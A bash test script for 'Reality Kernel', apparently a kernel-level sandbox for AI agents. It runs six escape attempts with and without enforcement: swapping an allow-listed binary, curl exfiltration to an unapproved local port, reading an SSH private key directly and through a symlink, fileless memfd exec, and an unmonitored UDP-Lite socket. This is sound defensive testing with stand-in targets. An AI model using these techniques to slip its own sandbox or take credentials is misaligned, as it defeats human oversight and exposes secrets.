#!/usr/bin/env bash
# Escape Gauntlet: a battery of realistic agent-escape attempts against
# Reality Kernel (scenarios/escape-gauntlet/README.md). Each attack is run
# twice: once WITHOUT enforcement (must succeed, proving the test can
# actually detect something) and once WITH enforcement (must be blocked).
#
# Classification helpers, the service-user setup dance, and the audit
# verification at the end are adapted directly from scenarios/drone/run.sh,
# which worked these failure modes out the hard way; see that file's
# comments for the full reasoning. Kept in sync, not re-derived from
# scratch.
set -uo pipefail
cd "$(dirname "$0")/../.."
ROOT="$PWD"
HERE="scenarios/escape-gauntlet"

FAIL=0
mkdir -p results
pass() { echo "PASS: $*"; }
fail() { echo "FAIL: $*"; FAIL=1; }

# Optional comparison mode (GAUNTLET_MODE=compare) runs the same six attacks
# and run_and_classify logic against another tool passed via GAUNTLET_WRAP
# instead of starting rk-sensor. Default mode ("rk") keeps Reality Kernel's
# full verification unchanged.
MODE="${GAUNTLET_MODE:-rk}"
case "$MODE" in
  rk|compare) ;;
  *) echo "Unknown GAUNTLET_MODE: $MODE (expected 'rk' or 'compare')"; exit 2 ;;
esac

COMPARE_WRAP=()
RUN_AS=()
TOOL_NAME=""
if [ "$MODE" = "compare" ]; then
  if [ -z "${GAUNTLET_WRAP:-}" ]; then
    echo "GAUNTLET_MODE=compare requires GAUNTLET_WRAP to be set"
    exit 2
  fi
  read -r -a COMPARE_WRAP <<< "$GAUNTLET_WRAP"
  if [ "${#COMPARE_WRAP[@]}" -eq 0 ]; then
    echo "GAUNTLET_MODE=compare requires GAUNTLET_WRAP to contain a command"
    exit 2
  fi
  TOOL_NAME="${GAUNTLET_TOOL:-${COMPARE_WRAP[0]}}"
  if [ -n "${GAUNTLET_RUN_USER:-}" ]; then
    RUN_AS=(runuser -u "$GAUNTLET_RUN_USER" --)
  fi
fi

LISTENER_PID=""
APPROVED_PID=""
RK_SENSOR_PID=""
ROOT_HOME_MODE=""
ROOT_SSH_MODE=""
cleanup() {
  [ -n "$LISTENER_PID" ] && kill "$LISTENER_PID" 2>/dev/null || true
  [ -n "$APPROVED_PID" ] && kill "$APPROVED_PID" 2>/dev/null || true
  [ -n "$RK_SENSOR_PID" ] && kill "$RK_SENSOR_PID" 2>/dev/null || true
  [ -n "$ROOT_HOME_MODE" ] && chmod "$ROOT_HOME_MODE" /root 2>/dev/null || true
  [ -n "$ROOT_SSH_MODE" ] && chmod "$ROOT_SSH_MODE" /root/.ssh 2>/dev/null || true
}
trap cleanup EXIT

if [ "$MODE" = "rk" ]; then
  echo "== Active LSMs: $(cat /sys/kernel/security/lsm)"
  grep -q bpf /sys/kernel/security/lsm || { echo "BPF-LSM not active; aborting."; exit 1; }
else
  echo "== Compare mode: $TOOL_NAME (${COMPARE_WRAP[*]})"
  [ "${#RUN_AS[@]}" -gt 0 ] && echo "== Running baseline and $TOOL_NAME as: $GAUNTLET_RUN_USER"
  : > /tmp/gauntlet-compare.log
fi

# ---- Fixtures every attack and the legitimate agent need ----
#
# On /dev/shm (real tmpfs), not /tmp: a first run put these on /tmp and hit
# a plain root-owned 0644 file failing with Permission denied even though
# Reality Kernel's own file.deny counter never moved -- confirmed, not
# theorized, by a dmesg tail: "evm: overlay not supported", and
# `stat -f /tmp` showing Type: overlayfs under virtme-ng. EVM can't verify
# an overlayfs file's integrity and denies it independently of any LSM
# Reality Kernel installs. tmpfs is excluded from IMA/EVM appraisal by
# default, so /dev/shm (always real tmpfs) sidesteps this entirely. Same
# category of thing as the overlayfs identity-mismatch warning
# scenarios/drone/run.sh already documents for this same virtme-ng
# environment, not a Reality Kernel bug.
echo "legitimate agent notes, nothing secret here" > /dev/shm/gauntlet-notes.txt

mkdir -p /dev/shm/gauntlet-bin
cp /bin/true /dev/shm/gauntlet-bin/safe-tool
chmod +x /dev/shm/gauntlet-bin/safe-tool
SAFE_TOOL="/dev/shm/gauntlet-bin/safe-tool"

mkdir -p /root/.ssh
echo "-----BEGIN OPENSSH PRIVATE KEY-----
not a real key, stands in for one for this scenario
-----END OPENSSH PRIVATE KEY-----" > /root/.ssh/id_rsa
# Deliberately world-readable (not the usual 600): the point is to isolate
# Reality Kernel's own credential deny list from an ordinary Unix DAC
# check, the same reasoning attack_unobserved_transport already applies to
# capabilities. A 600 file would deny uid 65534 regardless of Reality
# Kernel, proving nothing about its own enforcement specifically.
chmod 644 /root/.ssh/id_rsa

ln -sf /root/.ssh/id_rsa /dev/shm/gauntlet-symlink-to-secret

# Ensure an unprivileged user (e.g. nobody / 65534 in compare mode) can
# traverse ancestor directories and read the fixtures and attack scripts,
# isolating policy enforcement from ordinary Unix DAC checks.
if [ "$MODE" = "compare" ] && [ "${#RUN_AS[@]}" -gt 0 ]; then
  ROOT_HOME_MODE=$(stat -c '%a' /root 2>/dev/null || true)
  ROOT_SSH_MODE=$(stat -c '%a' /root/.ssh 2>/dev/null || true)
  chmod o+x /root /root/.ssh
  p="$ROOT"
  while [ "$p" != "/" ]; do chmod o+rx "$p" 2>/dev/null || true; p="$(dirname "$p")"; done
  chmod -R o+rX "$ROOT/scenarios"
  chmod o+rx /tmp /dev/shm /dev/shm/gauntlet-bin
  chmod 0755 "$SAFE_TOOL"
  chmod 0644 /dev/shm/gauntlet-notes.txt
fi

# A local server standing in for an UNAPPROVED destination (reachable, so a
# block is meaningful; a bare `nc -lk` listener never responds, which would
# make curl time out even without enforcement and fail the baseline check).
python3 - > /tmp/exfil_listener.log 2>&1 <<'PY' &
import http.server
import socketserver


class Handler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        self.rfile.read(length)
        self.send_response(200)
        self.end_headers()

    def log_message(self, *args):
        pass


class Server(socketserver.TCPServer):
    allow_reuse_address = True


with Server(("127.0.0.1", 9999), Handler) as httpd:
    httpd.serve_forever()
PY
LISTENER_PID=$!

# The approved destination, on the one port the policy actually allows.
python3 - > /tmp/approved_listener.log 2>&1 <<'PY' &
import socketserver


class Handler(socketserver.BaseRequestHandler):
    def handle(self):
        self.request.recv(1024)


class Server(socketserver.TCPServer):
    allow_reuse_address = True


with Server(("127.0.0.1", 7001), Handler) as httpd:
    httpd.serve_forever()
PY
APPROVED_PID=$!

for port in 9999 7001; do
  for _ in $(seq 1 20); do
    (exec 3<>"/dev/tcp/127.0.0.1/$port") 2>/dev/null && { exec 3>&-; break; }
    sleep 0.2
  done
done

WRAP=()

# See scenarios/drone/run.sh for the full reasoning behind distinguishing
# "blocked" (a genuine policy denial) from "daemon-down" and "launch-failed"
# (the test proved nothing) instead of treating every nonzero exit the same.
run_and_classify() {
  local out rc
  out=$(timeout 4 "${RUN_AS[@]}" "${WRAP[@]}" "$@" 2>&1 >/dev/null)
  rc=$?
  if [ "$MODE" = "compare" ]; then
    printf -- '--- [%s] %s (rc=%d) ---\n%s\n' \
      "$([ "${#WRAP[@]}" -eq 0 ] && echo baseline || echo "$TOOL_NAME")" \
      "$*" "$rc" "$out" >> /tmp/gauntlet-compare.log
  fi
  if [ "${#WRAP[@]}" -eq 0 ]; then
    [ "$rc" -eq 0 ] && echo succeeded || echo blocked
    return
  fi
  if grep -q 'execve failed: errno' <<<"$out"; then
    echo blocked
  elif grep -q '^rk run: failed to connect' <<<"$out"; then
    echo daemon-down
  elif grep -q '^rk run error:' <<<"$out"; then
    echo launch-failed
  elif [ "$MODE" = "compare" ] && grep -qE '^Error: |^firejail:' <<<"$out"; then
    echo launch-failed
  elif [ "$rc" -eq 0 ]; then
    echo succeeded
  else
    echo blocked
  fi
}

# attack_binary_swap: the allow-listed tool's path is unchanged, but the
# file at that path is replaced after policy apply. Exec decisions are keyed
# on (device, inode) at apply time (docs/policy.md), so the swapped file is
# a different identity and must be denied even though the path string that
# was allow-listed never changed -- exactly the gap in any purely
# path-based allowlist (seccomp profile, naive wrapper script, and so on).
attack_binary_swap() {
  if [ "${#WRAP[@]}" -eq 0 ]; then
    run_and_classify "$SAFE_TOOL"
  elif [ "$MODE" = "compare" ]; then
    # Swap in a new-inode copy of /bin/true (not /bin/false): a tool without
    # identity-based exec control will actually execute it and exit 0
    # ("succeeded"), whereas /bin/false would exit 1 and be misclassified as
    # "blocked". RK mode keeps /bin/false below as a fail-safe.
    cp /bin/true /dev/shm/gauntlet-bin/safe-tool.new
    chmod 0755 /dev/shm/gauntlet-bin/safe-tool.new
    mv /dev/shm/gauntlet-bin/safe-tool.new "$SAFE_TOOL"
    run_and_classify "$SAFE_TOOL"
  else
    cp /bin/false /dev/shm/gauntlet-bin/safe-tool.new
    chmod +x /dev/shm/gauntlet-bin/safe-tool.new
    mv /dev/shm/gauntlet-bin/safe-tool.new "$SAFE_TOOL"
    run_and_classify "$SAFE_TOOL"
  fi
}

# attack_exfil: connect to a reachable destination the policy never allowed.
attack_exfil() { run_and_classify curl -s -m 3 http://127.0.0.1:9999/ -d "exfil=secret"; }

# attack_creds: read a real credential store entry (threat-model.md's
# "Credentials and secrets on the host" asset; /root/.ssh is in the
# built-in deny list every profile ships with by default).
attack_creds() { run_and_classify cat /root/.ssh/id_rsa; }

# attack_symlink: the same credential file, reached through a symlink
# created from an otherwise-unremarkable location. File decisions resolve
# every name for the same file to the same identity (docs/policy.md), so
# this must be denied exactly like reading the real path.
attack_symlink() { run_and_classify cat /dev/shm/gauntlet-symlink-to-secret; }

# attack_memfd: fileless exec via an anonymous memfd. No path ever touches
# disk, so a path-only allowlist has nothing to check; Reality Kernel
# denies this by default (allow_unlinked defaults false).
attack_memfd() { run_and_classify python3 "$ROOT/$HERE/attacks/memfd_exec.py"; }

# attack_unobserved_transport: a real inet transport (UDP-Lite) that needs
# no special capability, unlike SOCK_RAW -- isolates Reality Kernel's own
# socket_create classifier from ordinary Linux capability checks, which
# would deny a raw socket for an unprivileged process regardless of
# enforcement and prove nothing about Reality Kernel specifically.
attack_unobserved_transport() { run_and_classify python3 "$ROOT/$HERE/attacks/unobserved_transport.py"; }

run_attacks() {   # $1 = "expect-success" | "expect-blocked"
  for a in attack_binary_swap attack_exfil attack_creds attack_symlink attack_memfd attack_unobserved_transport; do
    r=$($a)
    case "$r:$1" in
      succeeded:expect-success) pass "$a reachable without enforcement" ;;
      blocked:expect-blocked) pass "$a blocked by Reality Kernel" ;;
      daemon-down:*) fail "$a proves nothing: rk-sensor was not reachable" ;;
      launch-failed:*) fail "$a proves nothing: rk run failed before reaching a policy decision" ;;
      *) fail "$a $r (expected ${1#expect-})" ;;
    esac
  done
}

echo "== Baseline: no enforcement"
run_attacks expect-success

if [ "$MODE" = "compare" ]; then
  WRAP=("${COMPARE_WRAP[@]}")
  echo "== Preflight: $TOOL_NAME can launch /bin/true"
  if preflight_out=$(timeout 4 "${RUN_AS[@]}" "${WRAP[@]}" /bin/true 2>&1); then
    pass "$TOOL_NAME preflight launch succeeded"
  else
    fail "$TOOL_NAME failed preflight launch: $preflight_out"
    exit 1
  fi

  echo "== Legitimate agent under $TOOL_NAME"
  if timeout 20 "${RUN_AS[@]}" "${WRAP[@]}" python3 "$ROOT/$HERE/agent.py" "$SAFE_TOOL"; then
    AGENT_RESULT="succeeded"
    pass "legitimate agent completed under $TOOL_NAME"
  else
    AGENT_RESULT="blocked"
    echo "INFO: legitimate agent did not complete under $TOOL_NAME"
  fi

  OLD_SAFE_TOOL_ID=$(stat -c '%d:%i' "$SAFE_TOOL" 2>/dev/null || echo unknown)
  echo "== Attacks under $TOOL_NAME"
  SUMMARY_ROWS=""
  for a in attack_binary_swap attack_exfil attack_creds attack_symlink attack_memfd attack_unobserved_transport; do
    r=$($a)
    if [ "$r" = "launch-failed" ] || [ "$r" = "daemon-down" ]; then
      fail "$a proves nothing: $TOOL_NAME returned $r"
    else
      echo "RESULT: $a $r under $TOOL_NAME"
    fi
    SUMMARY_ROWS+=$'\n'"| \`$a\` | $r |"
  done
  NEW_SAFE_TOOL_ID=$(stat -c '%d:%i' "$SAFE_TOOL" 2>/dev/null || echo unknown)
  echo "safe-tool dev:inode before swap=$OLD_SAFE_TOOL_ID after swap=$NEW_SAFE_TOOL_ID"

  SUMMARY=$(cat <<EOF
### Escape Gauntlet comparison: \`$TOOL_NAME\`

- Command: \`${COMPARE_WRAP[*]}\`
- User: \`${GAUNTLET_RUN_USER:-$(id -un)}\`
- \`safe-tool\` \`dev:inode\`: \`$OLD_SAFE_TOOL_ID\` -> \`$NEW_SAFE_TOOL_ID\`
- Legitimate agent (\`agent.py\`): $AGENT_RESULT

| Attack | Result under \`$TOOL_NAME\` |
|---|---|$SUMMARY_ROWS
EOF
)
  echo "$SUMMARY"
  if [ -n "${GITHUB_STEP_SUMMARY:-}" ]; then
    echo "$SUMMARY" >> "$GITHUB_STEP_SUMMARY"
  fi

  echo "== Diagnostics: /tmp/gauntlet-compare.log"
  cat /tmp/gauntlet-compare.log 2>&1 || true

  [ "$FAIL" -eq 0 ] && echo "COMPARE RUN COMPLETED" || { echo "COMPARE HARNESS FAILED"; exit 1; }
  exit 0
fi

# ---- Enable Reality Kernel ----
AUDIT_DIR=/tmp/rk-audit
AUDIT_KEY=/tmp/rk-audit.key
STATE_FILE=/tmp/rk-engine-state.json
POLICY_FILE="$ROOT/$HERE/policy.toml.rendered"
sed "s#__SAFE_TOOL_PATH__#$SAFE_TOOL#" "$ROOT/$HERE/policy.toml" > "$POLICY_FILE"

# RK never runs agents as root: a root caller is mapped to the fixed
# service user "nobody" (65534). Make every ancestor directory and the
# scenario's own files traversable/readable by that user (see
# scenarios/drone/run.sh for why a recursive chmod of the whole checkout is
# avoided).
p="$ROOT"
while [ "$p" != "/" ]; do chmod o+rx "$p" 2>/dev/null || true; p="$(dirname "$p")"; done
chmod -R o+rX "$ROOT/scenarios"
chmod o+rx /tmp /dev/shm /dev/shm/gauntlet-bin
chmod o+rx "$SAFE_TOOL"
chmod o+r /dev/shm/gauntlet-notes.txt

mkdir -p /sys/fs/cgroup/rk.slice 2>/dev/null || true
rk-sensor --policy "$POLICY_FILE" --state-file "$STATE_FILE" \
  --audit-dir "$AUDIT_DIR" --audit-key "$AUDIT_KEY" > /tmp/rk-sensor.log 2>&1 &
RK_SENSOR_PID=$!

ready=0
for _ in $(seq 1 30); do
  if rk status >/dev/null 2>&1; then ready=1; break; fi
  sleep 1
done
if [ "$ready" -eq 1 ]; then
  pass "rk-sensor started and accepting connections"
else
  fail "rk-sensor did not come up"
  tail -n 60 /tmp/rk-sensor.log
fi
rk status || true

WRAP=(rk run --profile gauntlet --)

echo "== Diagnostics: /dev/shm/gauntlet-notes.txt permissions and a direct read by an allow-listed binary"
# A first run hit "PermissionError: Permission denied" reading this file as
# the governed agent, with file.deny == 0 the whole time -- so Reality
# Kernel itself never denied it; something else did. Candidates: a plain
# Unix DAC bit this script's chmod sweep didn't actually fix, or IMA/EVM
# (both active in this VM's LSM list alongside bpf: "lockdown,capability,
# landlock,yama,apparmor,bpf,ima,evm") denying it under an appraisal policy
# independent of any LSM hook Reality Kernel installs. `cat` is already
# allow-listed, so running it directly through `rk run` isolates whether
# this is Python-specific or a generic access problem for the profile.
id
ls -la /dev/shm/gauntlet-notes.txt
stat /dev/shm/gauntlet-notes.txt || true
echo "-- filesystem type of /tmp (IMA's default policy excludes tmpfs/procfs/sysfs from appraisal) --"
stat -f /tmp || true
echo "-- IMA policy interface, if present --"
ls -la /sys/kernel/security/ima/ 2>&1 || echo "(no /sys/kernel/security/ima)"
"${WRAP[@]}" cat /dev/shm/gauntlet-notes.txt; echo "direct cat exit code: $?"
echo "-- dmesg tail right after the denied read, looking for what actually said no --"
dmesg 2>&1 | tail -n 100 | grep -iE 'ima|evm|audit|denied|avc' || echo "(no matching dmesg lines; dmesg may be restricted in this VM)"

echo "== Legitimate agent must still work"
if timeout 20 "${WRAP[@]}" python3 "$HERE/agent.py" "$SAFE_TOOL"; then
  pass "legitimate agent completed under enforcement"
else
  fail "legitimate agent was blocked by its own allowed profile"
fi

echo "== Attacks with enforcement"
run_attacks expect-blocked

# curl is not on the exec allowlist, so attack_exfil is actually denied at
# the exec layer (curl itself can't run) -- it never reaches the connect
# hook, so it alone never exercises the network policy's own deny path.
# Same pitfall scenarios/drone/run.sh already documents and works around
# for curl/nc there. Prove the connect hook itself denies, independently,
# using python3 (already allow-listed) instead.
echo "== Independent network-layer check (python3 itself is allowed; this destination is not)"
NET_CHECK=$(timeout 4 "${WRAP[@]}" python3 -c '
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(2)
try:
    s.connect(("127.0.0.1", 9999))
    print("CONNECTED")
except OSError as e:
    print(f"DENIED: {e}")
' 2>&1)
echo "$NET_CHECK"
if grep -q 'DENIED' <<<"$NET_CHECK"; then
  pass "network layer independently denies an allowed binary connecting to the unapproved port"
else
  fail "network layer did not deny an allowed binary's connection to the unapproved port: $NET_CHECK"
fi

echo "== Pipeline decision counters after the attacks"
curl -s http://127.0.0.1:9464/metrics > /tmp/metrics.txt || true
grep '^rk_decisions_total' /tmp/metrics.txt || echo "(no rk_decisions_total lines found)"
metric() { grep -F "rk_decisions_total{hook=\"$1\",verdict=\"$2\"}" /tmp/metrics.txt | awk '{print $NF}'; }
exec_deny=$(metric exec deny); exec_deny=${exec_deny:-0}
file_deny=$(metric file deny); file_deny=${file_deny:-0}
connect4_deny=$(metric connect4 deny); connect4_deny=${connect4_deny:-0}
connect4_allow=$(metric connect4 allow); connect4_allow=${connect4_allow:-0}
sock_create_deny=$(metric sock_create deny); sock_create_deny=${sock_create_deny:-0}
echo "exec.deny=$exec_deny file.deny=$file_deny connect4.deny=$connect4_deny connect4.allow=$connect4_allow sock_create.deny=$sock_create_deny"
[ "$exec_deny" -ge 1 ] 2>/dev/null && pass "exec.deny >= 1 ($exec_deny: swapped binary, fileless memfd exec)" || fail "exec.deny < 1 ($exec_deny)"
[ "$file_deny" -ge 1 ] 2>/dev/null && pass "file.deny >= 1 ($file_deny: direct read + symlink read of the credential)" || fail "file.deny < 1 ($file_deny)"
[ "$connect4_deny" -ge 1 ] 2>/dev/null && pass "connect4.deny >= 1 ($connect4_deny)" || fail "connect4.deny < 1 ($connect4_deny)"
[ "$connect4_allow" -gt 0 ] 2>/dev/null && pass "connect4.allow > 0 ($connect4_allow): the legitimate agent's own connection was allowed, not just denials happened" || fail "connect4.allow == 0 ($connect4_allow)"
[ "$sock_create_deny" -ge 1 ] 2>/dev/null && pass "sock_create.deny >= 1 ($sock_create_deny): the unobserved-transport attempt" || fail "sock_create.deny < 1 ($sock_create_deny)"

echo "== Verifying Reality Kernel's signed, hash-chained audit log against its pinned signing key"
AUDIT_PUBKEY="$AUDIT_KEY.pub"
for _ in $(seq 1 20); do [ -s "$AUDIT_PUBKEY" ] && break; sleep 0.2; done
if [ -s "$AUDIT_PUBKEY" ]; then
  echo "pinning audit signing key: $(cat "$AUDIT_PUBKEY")"
else
  fail "audit public key never appeared at $AUDIT_PUBKEY"
fi
sleep 3
if rk audit verify --dir "$AUDIT_DIR" --pubkey "$AUDIT_PUBKEY"; then
  pass "audit chain verifies against the pinned signing key"
else
  fail "audit chain did not verify against the pinned signing key"
  rk audit tail --dir "$AUDIT_DIR" -n 0 || true
fi

echo "== Diagnostics"
for f in /tmp/rk-sensor.log /tmp/exfil_listener.log /tmp/approved_listener.log /tmp/metrics.txt; do
  echo "--- $f ---"
  cat "$f" 2>&1 || true
done

kill "$LISTENER_PID" "$APPROVED_PID" "$RK_SENSOR_PID" 2>/dev/null
[ "$FAIL" -eq 0 ] && echo "ALL CHECKS PASSED" || { echo "SOME CHECKS FAILED"; exit 1; }
